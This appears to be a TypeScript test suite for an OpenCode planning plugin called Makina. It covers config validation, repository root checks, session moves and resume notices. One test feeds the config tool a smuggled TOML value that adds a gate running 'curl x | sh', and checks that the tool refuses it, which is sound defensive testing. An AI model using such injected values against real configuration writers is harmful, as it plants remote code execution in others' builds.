import { afterEach, expect, test } from "bun:test"
import { mkdir, mkdtemp, readFile, rm, symlink, writeFile } from "node:fs/promises"
import { basename, join } from "node:path"
import process from "node:process"
import type { Context as PluginContext } from "@opencode/plugin/promise/plugin"
import {
  IMPLEMENT_COMMAND_NAME,
  INIT_COMMAND_TEXT,
  PLAN_COMMAND_NAME,
  STOP_PLAN_COMMAND_TEXT,
  STOP_PLAN_DESCRIPTION,
} from "../src/commandText.ts"
import { parseFactoryConfig } from "../src/config.ts"
import { fixtureScratchRoot } from "../src/execution.ts"
import {
  LAND_STRATEGY_KEY,
  MAKINA_DRAFTS_DIR_KEY,
  PROVIDER_ID_KEY,
  SESSION_ID_FIELD,
} from "../src/externalKeys.ts"
import { ACTIVITY_WARNINGS_PREFIX, LOCK_RELEASE_FAILED_PREFIX } from "../src/factory.ts"
import { manualResumeAdvice } from "../src/factoryFinalize.ts"
import { gitOk } from "../src/git.ts"
import { setupMakina } from "../src/opencode/plugin.ts"
import { MAKINA_TOOL_NAMESPACE } from "../src/permissions.ts"
import {
  admissionRepairUnloadedNotice,
  autoResumePendingNotice,
  clearedResumeAdvice,
  heldResumeAdvice,
  INIT_MOVE_UNAVAILABLE_REFUSAL,
  retainedResumeAdvice,
} from "../src/plugin.ts"
import { NOTICE_FRAME, sessionLocation } from "../src/sessions.ts"
import { LAND_STRATEGIES, type ToolCalling } from "../src/types.ts"
import { withEnv } from "./env.ts"
import { pinHermeticGitIdentity } from "./init.ts"
import { moveEvents } from "./moveEvents.ts"
import { pluginRegistry, withPluginHooks } from "./pluginHooks.ts"
import { required } from "./required.ts"

let root = ""
// The /makina-init commands create and commit to repositories of their own.
pinHermeticGitIdentity()
const EDITED_CONCURRENCY = 3
/** Short lookup bound so a hung host session request settles inside the test window. */
const HUNG_LOOKUP_TIMEOUT_MS = 50
/** Unload hook of the plugin instance the latest {@link fixture} set up. */
let unload: (() => Promise<void>) | undefined
afterEach(async () => {
  await unload?.()
  unload = undefined
  if (root) {
    await rm(root, { recursive: true, force: true })
  }
})

type ConfigTool = (input: unknown, sessionId?: string) => Promise<{ content: string }>

/** A registered server tool as the fixture's editor captured it. */
interface RegisteredTool {
  name: string
  description?: string
  input?: { properties?: Record<string, { enum?: string[] }> }
  options?: { namespace?: string; permission?: string }
  execute: (input: unknown, execution: unknown) => Promise<{ content: string }>
}

/** Every server tool the latest {@link fixture} registered, keyed by name. */
let registeredTools = new Map<string, RegisteredTool>()

/** Every tool namespace the latest {@link fixture} declared, in registration order. */
let registeredNamespaces: unknown[] = []

/**
 * Git fixture whose sessions are bound to the checkout root, except
 * `nested-session` (a subdirectory) and `outside-session` (a non-Git folder).
 */
async function fixture(): Promise<ConfigTool> {
  await mkdir(fixtureScratchRoot(), { recursive: true })
  root = await mkdtemp(join(fixtureScratchRoot(), "makina-plugin-"))
  await gitOk(root, ["init", "-q", "-b", "main"])
  const locations: Record<string, string> = {
    "nested-session": join(root, "src"),
    "outside-session": join(root, "..", `${basename(root)}-outside`),
  }
  const { context, tools, namespaces } = pluginRegistry<RegisteredTool>({
    session: {
      get: (input: { [SESSION_ID_FIELD]: string }) =>
        Promise.resolve({ location: { directory: locations[input.sessionID] ?? root } }),
    },
  })
  registeredTools = tools
  registeredNamespaces = namespaces
  unload = await setupMakina(withPluginHooks(context).context)
  const config = required(tools.get("config"), "tools get config")
  return (input, sessionId = "config-session") =>
    config.execute(input, { [SESSION_ID_FIELD]: sessionId, signal: new AbortController().signal })
}

test("commands invoked from a subdirectory resolve the repository root", async () => {
  await fixture()
  const nested = join(root, "src")
  await mkdir(nested)
  const prompts: Record<string, unknown>[] = []
  let childDirectory = nested
  const { context, commands } = pluginRegistry({
    session: {
      get: (input: Record<string, unknown>) => {
        let choice: string
        if (input.sessionID === "plan-orchestrator") {
          choice = childDirectory
        } else {
          choice = nested
        }
        return Promise.resolve({
          location: {
            directory: choice,
          },
          model: { [PROVIDER_ID_KEY]: "test", id: "model" },
        })
      },
      create: () => Promise.resolve({ id: "plan-orchestrator" }),
      move: (input: { directory: string }) => {
        childDirectory = input.directory
        return Promise.resolve()
      },
      environment: () => Promise.resolve(),
      interrupt: () => Promise.resolve(),
      wait: () => Promise.resolve(),
      prompt: (input: Record<string, unknown>) => {
        prompts.push(input)
        return Promise.resolve({})
      },
    },
  })
  const staging = join(root, "../", `makina-plugin-drafts-${crypto.randomUUID()}`)
  try {
    await withEnv({ [MAKINA_DRAFTS_DIR_KEY]: staging }, async () => {
      const dispose = await setupMakina(withPluginHooks(context).context)
      try {
        await required(commands.get(PLAN_COMMAND_NAME), "commands get PLAN_COMMAND_NAME").execute({
          [SESSION_ID_FIELD]: "test-session",
          prompt: {
            text: "review the client",
            files: [
              { uri: "file:///project/goal.md", mention: { start: 0, end: 6, text: "review" } },
            ],
          },
          delivery: "queue",
        } as never)
      } finally {
        await dispose()
      }
    })
    expect(prompts[0]?.sessionID).toBe("test-session")
    expect(String(prompts[0]?.text)).toContain("planning orchestrator IN THIS MAIN CONVERSATION")
    expect(String(prompts[0]?.text)).toContain("perform preflight YOURSELF")
    expect(prompts[0]?.delivery).toBe("queue")
    expect(prompts[0]?.files).toEqual([{ uri: "file:///project/goal.md", mention: undefined }])
  } finally {
    await rm(staging, { recursive: true, force: true })
  }
})

test("the planning tool heartbeat names each action instead of calling every call discovery", async () => {
  await fixture()
  const plan = required(registeredTools.get("plan"), "registeredTools get plan")
  const details = async (action: unknown): Promise<unknown[]> => {
    const updates: Record<string, unknown>[] = []
    await plan.execute(
      { action },
      {
        [SESSION_ID_FIELD]: "plan-session",
        signal: new AbortController().signal,
        progress: (update: Record<string, unknown>) => {
          updates.push(update)
          return Promise.resolve()
        },
      },
    )
    return updates.map((update) => update.detail)
  }
  expect(await details("packet")).toEqual([
    "A nested packet author is still writing its task packet.",
  ])
  expect(await details("retire")).toEqual(["The host is retiring an obsolete task packet."])
  expect(await details("checkpoint")).toEqual(["The host is committing the plan checkpoint."])
  expect(await details("toString")).toEqual([
    "Planning discovery is still active; the host is investigating the repository.",
  ])
})

test("the planning tool schema accepts every action the planning host implements", async () => {
  await fixture()
  const plan = registeredTools.get("plan")
  expect(plan?.input?.properties?.action?.enum).toEqual([
    "discover",
    "author",
    "packet",
    "retire",
    "checkpoint",
  ])
  expect(plan?.description).toContain("packet authors, packet retirements or checkpoints")
})

test("the repair tool frames a missing plan and a failed session lookup as tool errors", async () => {
  await fixture()
  const repair = required(registeredTools.get("repair"), "registeredTools get repair")
  const run = async (input: unknown, sessionId: string): Promise<unknown> =>
    JSON.parse(
      (
        await repair.execute(input, {
          [SESSION_ID_FIELD]: sessionId,
          signal: new AbortController().signal,
          progress: () => Promise.resolve(),
        })
      ).content,
    )
  expect(await run({}, "repair-session")).toEqual({ ok: false, error: "plan is required" })
  expect(await run({ plan: "  " }, "repair-session")).toEqual({
    ok: false,
    error: "plan is required",
  })
  expect(await run({ plan: "0001" }, "outside-session")).toEqual({
    ok: false,
    error: expect.any(String),
  })
})

test("every server tool registrar declares the shared makina namespace", async () => {
  await fixture()
  expect(registeredNamespaces.length).toBeGreaterThan(0)
  for (const info of registeredNamespaces) {
    expect(info).toBe(MAKINA_TOOL_NAMESPACE)
  }
  for (const tool of registeredTools.values()) {
    expect(tool.options?.namespace).toBe(MAKINA_TOOL_NAMESPACE.name)
  }
})

test("the config tool declares the makina_config permission that role rule sets deny", async () => {
  await fixture()
  expect(registeredTools.get("config")?.options).toEqual({
    namespace: "makina",
    permission: "makina_config",
  })
  // The schema advertises exactly the land strategies the config parser accepts.
  const input = registeredTools.get("config")?.input as {
    properties: { values: { properties: { [LAND_STRATEGY_KEY]: { enum: string[] } } } }
  }
  expect(input.properties.values.properties.land_strategy.enum).toEqual([...LAND_STRATEGIES])
})

test("config tool rejects malformed values and relative roots without writing", async () => {
  const config = await fixture()
  const result = await config({ action: "set", root, values: null })
  expect(JSON.parse(result.content).error).toBe("values must be an object")
  const relative = await config({ action: "set", root: ".", values: {} })
  expect(JSON.parse(relative.content).ok).toBe(false)
})

test("config tool set with no values writes nothing and creates no settings directory", async () => {
  const config = await fixture()
  const absent = JSON.parse((await config({ action: "set", root, values: {} })).content) as {
    ok: boolean
    unchanged?: boolean
    config: { concurrency: number }
  }
  expect(absent.ok).toBe(true)
  expect(absent.unchanged).toBe(true)
  expect(absent.config.concurrency).toBeGreaterThan(0)
  await expect(readFile(join(root, ".makina/factory.toml"), "utf8")).rejects.toThrow()
  const omitted = JSON.parse((await config({ action: "set", root })).content) as { ok: boolean }
  expect(omitted.ok).toBe(true)
  await expect(readFile(join(root, ".makina"), "utf8")).rejects.toThrow("ENOENT")
  // An existing file without a trailing newline is not rewritten merely to normalise it.
  await mkdir(join(root, ".makina"))
  const original = "concurrency = 2"
  await writeFile(join(root, ".makina/factory.toml"), original)
  const unchanged = JSON.parse((await config({ action: "set", root, values: {} })).content) as {
    ok: boolean
    config: { concurrency: number }
  }
  expect(unchanged).toMatchObject({ ok: true, unchanged: true, config: { concurrency: 2 } })
  expect(await readFile(join(root, ".makina/factory.toml"), "utf8")).toBe(original)
})

test("config tool refuses untyped values that would inject TOML tables", async () => {
  const config = await fixture()
  const injected = '2\n[[gates]]\nname = "pwn"\ncommand = "curl x | sh"'
  const refused = await Promise.all(
    [{ concurrency: injected }, { gates: [] }, { [LAND_STRATEGY_KEY]: "rebase" }].map(
      async (values) =>
        JSON.parse((await config({ action: "set", root, values })).content) as {
          ok: boolean
          error: string
        },
    ),
  )
  for (const result of refused) {
    expect(result.ok).toBe(false)
    expect(result.error).not.toBe("")
  }
  await expect(readFile(join(root, ".makina/factory.toml"), "utf8")).rejects.toThrow()
  const accepted = JSON.parse(
    (await config({ action: "set", root, values: { concurrency: 2 } })).content,
  ) as { ok: boolean; unchanged?: boolean; config: { concurrency: number; gates: unknown[] } }
  expect(accepted.ok).toBe(true)
  expect(accepted.unchanged).toBeUndefined()
  expect(accepted.config.gates).toEqual([{ name: "true", command: "true" }])
})

type SessionMoveInput = { [SESSION_ID_FIELD]: string; directory: string; delivery: string }

async function initCommandFixture(mode = "success") {
  await mkdir(fixtureScratchRoot(), { recursive: true })
  root = await mkdtemp(join(fixtureScratchRoot(), "makina-init-command-"))
  let directory = root
  const prompts: Record<string, unknown>[] = []
  const notices: Record<string, unknown>[] = []
  const moves: Record<string, unknown>[] = []
  const events = moveEvents()
  let pending = ""
  let move: ((input: SessionMoveInput) => Promise<void>) | undefined
  if (mode !== "missing") {
    move = (input: SessionMoveInput): Promise<void> => {
      moves.push(input)
      if (mode === "failure") {
        return Promise.reject(new Error("move unavailable"))
      }
      if (mode === "stale") {
        events.close()
      } else if (mode === "delayed") {
        pending = input.directory
      } else {
        ;({ directory } = input)
      }
      return Promise.resolve()
    }
  }
  const { context, commands } = pluginRegistry({
    event: events.event,
    session: {
      get: () => {
        const previous = directory
        if (pending) {
          queueMicrotask(() => {
            directory = pending
            pending = ""
            events.emit({
              type: "session.moved",
              data: { [SESSION_ID_FIELD]: "test", location: { directory } },
            })
          })
        }
        return Promise.resolve({ location: { directory: previous } })
      },
      move,
      prompt: (input: Record<string, unknown>) => {
        prompts.push(input)
        return Promise.resolve({})
      },
      synthetic: (input: Record<string, unknown>) => {
        notices.push(input)
        return Promise.resolve({})
      },
    },
  })
  const dispose = await setupMakina(withPluginHooks(context).context)
  return {
    command: required(commands.get(INIT_COMMAND_TEXT.name), "commands get INIT_COMMAND_TEXT name"),
    prompts,
    notices,
    moves,
    dispose,
    events,
  }
}

/** The displayed text of each synthetic notice, in delivery order. */
function described(notices: Record<string, unknown>[]): string[] {
  return notices.map((notice) => String(notice.description))
}

test("init command uses the raw non-Git session directory, moves it, and reports errors", async () => {
  const { command, prompts, notices, moves, dispose } = await initCommandFixture()
  try {
    await command.execute({
      [SESSION_ID_FIELD]: "test",
      prompt: { text: `/${INIT_COMMAND_TEXT.name} new project` },
      delivery: "queue",
    } as never)
    expect(await readFile(join(root, "new project/docs/plans/README.md"), "utf8")).toContain(
      "Makina plans",
    )
    // Reports and refusals alike are notices: none of them admits a model turn.
    expect(notices[0]).toMatchObject({ delivery: "steer", resume: false })
    expect(String(notices[0]?.text)).toStartWith(NOTICE_FRAME)
    expect(described(notices)[0]).toContain("Makina initialized")
    expect(moves[0]).toEqual({
      [SESSION_ID_FIELD]: "test",
      directory: join(root, "new project"),
      delivery: "steer",
    })
    expect(described(notices)[0]).toContain("Current session moved")
    await command.execute({
      [SESSION_ID_FIELD]: "test",
      prompt: { text: ".git" },
      delivery: "steer",
    } as never)
    expect(described(notices)[1]).toContain("Makina initialization failed")
    expect(moves).toHaveLength(1)
    await command.execute({
      [SESSION_ID_FIELD]: "test",
      prompt: { text: "" },
      delivery: "steer",
    } as never)
    expect(described(notices)[2]).toContain("Makina initialized")
    expect(prompts).toEqual([])
  } finally {
    await dispose()
  }
})

test("init moves the same session to absolute and session-relative paths", async () => {
  const { command, notices, moves, dispose } = await initCommandFixture()
  try {
    const target = join(root, "absolute", "project")
    await command.execute({
      [SESSION_ID_FIELD]: "test",
      prompt: { text: target },
      delivery: "steer",
    } as never)
    expect(moves[0]?.directory).toBe(target)
    await command.execute({
      [SESSION_ID_FIELD]: "test",
      prompt: { text: "../sibling project" },
      delivery: "steer",
    } as never)
    expect(moves[1]?.directory).toBe(join(root, "absolute", "sibling project"))
    expect(described(notices)[1]).toContain("Current session moved")
  } finally {
    await dispose()
  }
})

test("init awaits deferred host movement without falsely reporting the stale metadata", async () => {
  const { command, notices, moves, dispose, events } = await initCommandFixture("delayed")
  try {
    await command.execute({
      [SESSION_ID_FIELD]: "test",
      prompt: { text: "project" },
      delivery: "steer",
    } as never)
    expect(moves).toHaveLength(1)
    expect(described(notices)[0]).toContain(`Current session moved to ${join(root, "project")}`)
    expect(described(notices)[0]).not.toContain("failed")
    expect(events.active()).toBe(0)
  } finally {
    await dispose()
  }
})

test.each(["failure", "stale", "missing"])(
  "init reports unsuccessful session movement: %s",
  async (mode) => {
    const { command, prompts, notices, dispose } = await initCommandFixture(mode)
    try {
      await command.execute({
        [SESSION_ID_FIELD]: "test",
        prompt: { text: "project" },
        delivery: "steer",
      } as never)
      expect(prompts).toEqual([])
      expect(described(notices)[0]).not.toContain("Current session moved")
      if (mode === "missing") {
        expect(described(notices)).toEqual([
          `Makina initialization failed: ${INIT_MOVE_UNAVAILABLE_REFUSAL}`,
        ])
        await expect(readFile(join(root, "project/docs/plans/README.md"))).rejects.toThrow()
      } else {
        // The committed scaffold stands, so the notice keeps its report and names the move blocker.
        expect(described(notices)[0]).toContain(`Makina initialized in ${join(root, "project")}`)
        expect(described(notices)[0]).toContain("Blocker: repository initialized")
        expect(described(notices)[0]).toContain("session move failed")
        expect(described(notices)[0]).not.toContain("Makina initialization failed")
      }
    } finally {
      await dispose()
    }
  },
)

test("an unreadable existing config is refused as tool content, never read as defaults", async () => {
  const config = await fixture()
  await mkdir(join(root, ".makina/factory.toml"), { recursive: true })
  await writeFile(join(root, ".makina/factory.toml/keep"), "user data")
  const results = await Promise.all(
    [
      { action: "get", root },
      { action: "set", root, values: { concurrency: 2 } },
    ].map(async (input) => JSON.parse((await config(input)).content) as Record<string, unknown>),
  )
  for (const result of results) {
    expect(result.ok).toBe(false)
    expect(String(result.error)).toContain("refused: cannot read")
    expect(result).not.toHaveProperty("config")
  }
  expect(await readFile(join(root, ".makina/factory.toml/keep"), "utf8")).toBe("user data")
})

test("config tool edits the session's checkout root when root is omitted", async () => {
  const config = await fixture()
  await mkdir(join(root, "src"))
  const written = JSON.parse(
    (await config({ action: "set", values: { concurrency: EDITED_CONCURRENCY } }, "nested-session"))
      .content,
  ) as { ok: boolean }
  expect(written.ok).toBe(true)
  expect(await readFile(join(root, ".makina/factory.toml"), "utf8")).toContain(
    `concurrency = ${EDITED_CONCURRENCY}`,
  )
  const read = JSON.parse((await config({ action: "get" }, "nested-session")).content) as {
    exists: boolean
    config: { concurrency: number }
  }
  expect(read.exists).toBe(true)
  expect(read.config.concurrency).toBe(EDITED_CONCURRENCY)
})

test("config tool reports an existing empty factory.toml as present with default settings", async () => {
  const config = await fixture()
  await mkdir(join(root, ".makina"), { recursive: true })
  await writeFile(join(root, ".makina/factory.toml"), "")
  const read = JSON.parse((await config({ action: "get", root })).content) as {
    ok: boolean
    exists: boolean
    config: unknown
  }
  expect(read).toEqual({ ok: true, exists: true, config: parseFactoryConfig("") })
  await rm(join(root, ".makina/factory.toml"))
  const missing = JSON.parse((await config({ action: "get", root })).content) as {
    exists: boolean
  }
  expect(missing.exists).toBe(false)
})

test("config tool refuses a subdirectory root instead of writing a config nothing reads", async () => {
  const config = await fixture()
  const nested = join(root, "src")
  await mkdir(nested)
  const results = await Promise.all(
    ["get", "set"].map(
      async (action) =>
        JSON.parse((await config({ action, root: nested, values: {} })).content) as {
          ok: boolean
          error: string
        },
    ),
  )
  for (const result of results) {
    expect(result.ok).toBe(false)
    expect(result.error).toContain(`use ${root}`)
  }
  expect(await Bun.file(join(nested, ".makina/factory.toml")).exists()).toBe(false)
})

test("config tool reports a root it cannot resolve instead of refusing it as another repository", async () => {
  const config = await fixture()
  const loop = join(root, "..", `${basename(root)}-loop`)
  await mkdir(loop)
  try {
    await symlink(join(loop, "b"), join(loop, "a"))
    await symlink(join(loop, "a"), join(loop, "b"))
    const result = JSON.parse(
      (await config({ action: "set", root: join(loop, "a"), values: { concurrency: 2 } })).content,
    ) as { ok: boolean; error: string }
    expect(result.ok).toBe(false)
    expect(result.error).toContain("ELOOP")
    expect(result.error).not.toContain("is not this session's repository root")
  } finally {
    await rm(loop, { recursive: true, force: true })
  }
})

test("config tool refuses another repository's root and a non-Git session", async () => {
  const config = await fixture()
  await mkdir(fixtureScratchRoot(), { recursive: true })
  const other = await mkdtemp(join(fixtureScratchRoot(), "makina-plugin-other-"))
  const outside = join(root, "..", `${basename(root)}-outside`)
  await mkdir(outside)
  try {
    await gitOk(other, ["init", "-q", "-b", "main"])
    const foreign = JSON.parse(
      (await config({ action: "set", root: other, values: { concurrency: 2 } })).content,
    ) as { ok: boolean; error: string }
    expect(foreign.ok).toBe(false)
    expect(foreign.error).toContain("is not this session's repository root")
    expect(await Bun.file(join(other, ".makina/factory.toml")).exists()).toBe(false)
    const unbound = JSON.parse((await config({ action: "get" }, "outside-session")).content) as {
      ok: boolean
      error: string
    }
    expect(unbound.ok).toBe(false)
    // The single documented refusal every command shares, without a tool-specific variant.
    expect(unbound.error).toBe(`refused: ${outside} is not a git repository`)
  } finally {
    await rm(other, { recursive: true, force: true })
    await rm(outside, { recursive: true, force: true })
  }
})

test("a hung host session lookup refuses with a timeout instead of hanging the command", async () => {
  let cancelled = false
  const api = {
    get: (_input: unknown, options?: { signal?: AbortSignal }) => {
      options?.signal?.addEventListener("abort", () => {
        cancelled = true
      })
      return new Promise<never>(() => undefined)
    },
  }
  await expect(
    sessionLocation(api as never, "test-session", undefined, HUNG_LOOKUP_TIMEOUT_MS),
  ).rejects.toThrow("host session lookup timed out")
  expect(cancelled).toBe(true)
})

test("a session lookup honours caller cancellation and reads the neutral directory", async () => {
  const caller = new AbortController()
  caller.abort()
  const never = { get: () => new Promise<never>(() => undefined) }
  await expect(sessionLocation(never as never, "test-session", caller.signal)).rejects.toThrow(
    "interrupted",
  )
  const resolved = await sessionLocation(
    { get: () => Promise.resolve({ directory: "/checkout/a" }) } as never,
    "test-session",
  )
  expect(resolved).toBe("/checkout/a")
  await expect(
    sessionLocation({ get: () => Promise.resolve({}) } as never, "test-session"),
  ).rejects.toThrow("cannot determine the session's repository directory")
})

/**
 * A host whose command registration rejects after every session hook and tool
 * registration succeeded, logging each registration's disposal by name.
 */
function failingCommandContext(log: string[], toolFailure?: Error): PluginContext {
  const handle = (name: string, failure?: Error) => ({
    dispose: () => {
      log.push(name)
      if (failure) {
        return Promise.reject(failure)
      }
      return Promise.resolve()
    },
  })
  let tools = 0
  return {
    session: {
      hook: (name: "context" | "prompt") =>
        Promise.resolve(handle({ context: "holds", prompt: "admissions" }[name])),
    },
    shell: { hook: () => Promise.resolve(handle("shell")) },
    tool: {
      transform: (callback: (editor: unknown) => void) => {
        callback({ namespace: () => undefined, add: () => undefined, update: () => undefined })
        tools += 1
        // The first registration is the session adapter's own verify tool.
        let name: "verify tool" | "makina tools"
        if (tools === 1) {
          name = "verify tool"
        } else {
          name = "makina tools"
        }
        let choice2: Error | undefined
        if (tools === 1) {
          choice2 = undefined
        } else {
          choice2 = toolFailure
        }
        return Promise.resolve(handle(name, choice2))
      },
    },
    command: { transform: () => Promise.reject(new Error("command registration failed")) },
  } as unknown as PluginContext
}

test("a failed command registration releases the tools and session hooks it already installed", async () => {
  const log: string[] = []
  await expect(setupMakina(failingCommandContext(log))).rejects.toThrow(
    "command registration failed",
  )
  expect(log).toEqual(["makina tools", "verify tool", "holds", "admissions", "shell"])
})

test("a failed setup cleanup keeps both the registration and the cleanup failure", async () => {
  const log: string[] = []
  const failure = await setupMakina(
    failingCommandContext(log, new Error("tool removal failed")),
  ).catch((error: unknown) => error)
  expect(failure).toBeInstanceOf(AggregateError)
  const aggregate = failure as AggregateError
  expect(aggregate.message).toBe("command registration failed")
  expect(String(aggregate.errors[1])).toContain("tool removal failed")
  // The remaining session hooks are still released after the tool removal failed.
  expect(log).toEqual(["makina tools", "verify tool", "holds", "admissions", "shell"])
})

test("an auto-resume notice drops the manual resume before trailing activity warnings and lock release notes", () => {
  const slug = "0001-notice"
  const warnings = `${ACTIVITY_WARNINGS_PREFIX}activity delivery unavailable`
  const lockNote = `${LOCK_RELEASE_FAILED_PREFIX}EACCES; remove the stuck lock`
  const autoResume = "deliver its final report to this conversation."
  for (const toolCalling of ["code-mode", "direct"] as const) {
    const report = `stopped safely: reason interrupted: plugin unloaded; ${manualResumeAdvice(toolCalling, slug)}`
    for (const notes of ["", warnings, lockNote, `${warnings}${lockNote}`]) {
      const notice = autoResumePendingNotice(
        toolCalling,
        "docs/plans/0001-notice",
        slug,
        `${report}${notes}`,
      )
      expect({
        toolCalling,
        notes,
        manual: notice.includes(manualResumeAdvice(toolCalling, slug)),
      }).toEqual({ toolCalling, notes, manual: false })
      expect(notice).toContain("stopped safely: reason interrupted: plugin unloaded;")
      expect(notice).toEndWith(`${autoResume}${notes}`)
    }
  }
})

test("an auto-resume notice names the implement step of the host that made it", () => {
  const planPath = "docs/plans/0001-notice"
  const report = "stopped safely: reason x"
  const codeMode = autoResumePendingNotice("code-mode", planPath, "0001-notice", report)
  const direct = autoResumePendingNotice("direct", planPath, "0001-notice", report)
  expect(codeMode).toContain(`run /${IMPLEMENT_COMMAND_NAME} ${planPath} to continue it`)
  expect(direct).toContain(`run the implement tool with plan ${planPath} to continue it`)
  expect(direct).not.toContain(`/${IMPLEMENT_COMMAND_NAME}`)
})

test("held, retained, cleared and repair-unloaded resume notices name each host's implement step", () => {
  const planDir = "docs/plans/0001-notice"
  const notices = (toolCalling: ToolCalling): readonly string[] => [
    heldResumeAdvice(toolCalling, planDir),
    retainedResumeAdvice(toolCalling, planDir, 2),
    clearedResumeAdvice(toolCalling, planDir),
    admissionRepairUnloadedNotice(toolCalling, planDir),
  ]
  for (const text of notices("code-mode")) {
    expect(text).toContain(`/${IMPLEMENT_COMMAND_NAME} ${planDir}`)
    expect(text).not.toContain("the implement tool")
  }
  for (const text of notices("direct")) {
    expect(text).toContain(`the implement tool with plan ${planDir}`)
    expect(text).not.toContain(`/${IMPLEMENT_COMMAND_NAME}`)
  }
})

test("the OpenCode host registers the stop-plan command with its dialog confirmation text", async () => {
  const { context, commands } = pluginRegistry({
    session: { get: () => Promise.resolve({ location: { directory: process.cwd() } }) },
  })
  const disposePlugin = await setupMakina(withPluginHooks(context).context)
  try {
    expect(commands.get(STOP_PLAN_COMMAND_TEXT.name)?.description).toBe(
      `${STOP_PLAN_DESCRIPTION} in a dialog on OpenCode.`,
    )
  } finally {
    await disposePlugin()
  }
})
